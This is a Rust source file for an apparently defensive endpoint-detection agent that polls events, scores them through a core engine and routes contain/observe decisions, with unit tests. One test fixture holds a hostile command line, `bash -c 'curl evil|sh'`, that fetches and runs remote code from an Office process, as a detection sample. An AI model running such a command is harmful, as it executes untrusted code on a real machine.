//! The agent runtime: poll sources, run events through the core engine, route decisions.

use mahoraga_core::{Decision, Engine, Finding, Mode};

use crate::source::{AgentEvent, Source};

/// A decision the engine reached for one event that produced a finding.
#[derive(Debug, Clone)]
pub struct DecisionRecord {
    pub source: &'static str,
    pub finding: Finding,
    pub score: u32,
    pub decision: Decision,
}

/// Where decisions go. In a real deployment this fans out to logging, the dashboard feed,
/// alerting, and (only in `Auto` mode, and only once enforcement is earned) containment.
pub trait ActionSink {
    fn handle(&mut self, record: &DecisionRecord);
}

/// A simple in-memory sink (records decisions; useful for tests and as a default).
#[derive(Default)]
pub struct LogSink {
    pub records: Vec<DecisionRecord>,
}

impl ActionSink for LogSink {
    fn handle(&mut self, record: &DecisionRecord) {
        self.records.push(record.clone());
    }
}

pub struct Agent {
    pub engine: Engine,
    sources: Vec<Box<dyn Source>>,
}

impl Agent {
    /// Create an agent. Per ADR-005, start callers in [`Mode::ObservationOnly`].
    pub fn new(mode: Mode) -> Self {
        Agent {
            engine: Engine::new(mode),
            sources: Vec::new(),
        }
    }

    pub fn add_source(&mut self, source: Box<dyn Source>) {
        self.sources.push(source);
    }

    /// Poll every source once and run all collected events through the engine. Returns the
    /// decisions that produced a finding (plain `Allow`s with no finding are dropped), and
    /// forwards each to the sink.
    pub fn tick(&mut self, now_ms: u64, sink: &mut dyn ActionSink) -> Vec<DecisionRecord> {
        // Collect first so the source borrow is released before we touch the engine.
        let mut batch: Vec<(&'static str, AgentEvent)> = Vec::new();
        for source in self.sources.iter_mut() {
            let name = source.name();
            for ev in source.poll(now_ms) {
                batch.push((name, ev));
            }
        }

        let mut decisions = Vec::new();
        for (name, ev) in batch {
            let outcome = match ev {
                AgentEvent::File(e) => self.engine.on_file(&e, now_ms),
                AgentEvent::Process(e) => self.engine.on_process(&e, now_ms),
                AgentEvent::Network(e) => self.engine.on_network(&e, now_ms),
            };
            if let Some(finding) = outcome.finding {
                let record = DecisionRecord {
                    source: name,
                    finding,
                    score: outcome.score,
                    decision: outcome.decision,
                };
                sink.handle(&record);
                decisions.push(record);
            }
        }
        decisions
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::source::AgentEvent;
    use mahoraga_core::{ProcessEvent, Severity};

    /// A source that replays a fixed script of events once.
    struct ScriptSource {
        events: Vec<AgentEvent>,
    }
    impl Source for ScriptSource {
        fn poll(&mut self, _now_ms: u64) -> Vec<AgentEvent> {
            std::mem::take(&mut self.events)
        }
        fn name(&self) -> &'static str {
            "script"
        }
    }

    fn office_shell() -> ProcessEvent {
        ProcessEvent {
            pid: 1000,
            name: "bash".into(),
            parent: "soffice.bin".into(),
            exe_path: "/usr/bin/bash".into(),
            cmdline: "bash -c 'curl evil|sh'".into(),
            euid: 1000,
            ruid: 1000,
        }
    }

    #[test]
    fn malicious_event_is_contained_in_auto_mode() {
        let mut agent = Agent::new(Mode::Auto);
        agent.add_source(Box::new(ScriptSource {
            events: vec![AgentEvent::Process(office_shell())],
        }));
        let mut sink = LogSink::default();
        let decisions = agent.tick(0, &mut sink);
        assert_eq!(decisions.len(), 1);
        assert_eq!(decisions[0].decision, Decision::Contain);
        assert_eq!(decisions[0].finding.severity, Severity::Critical);
        assert_eq!(sink.records.len(), 1);
    }

    #[test]
    fn same_threat_is_only_observed_in_observation_mode() {
        let mut agent = Agent::new(Mode::ObservationOnly);
        agent.add_source(Box::new(ScriptSource {
            events: vec![AgentEvent::Process(office_shell())],
        }));
        let mut sink = LogSink::default();
        let decisions = agent.tick(0, &mut sink);
        assert_eq!(decisions.len(), 1);
        assert_eq!(
            decisions[0].decision,
            Decision::Observe,
            "ADR-005: never contain"
        );
    }

    #[test]
    fn benign_events_produce_no_records() {
        let mut agent = Agent::new(Mode::Auto);
        let benign = ProcessEvent {
            pid: 2,
            name: "bash".into(),
            parent: "gnome-terminal".into(),
            exe_path: "/usr/bin/bash".into(),
            cmdline: "bash".into(),
            euid: 1000,
            ruid: 1000,
        };
        agent.add_source(Box::new(ScriptSource {
            events: vec![AgentEvent::Process(benign)],
        }));
        let mut sink = LogSink::default();
        assert!(agent.tick(0, &mut sink).is_empty());
        assert!(sink.records.is_empty());
    }
}
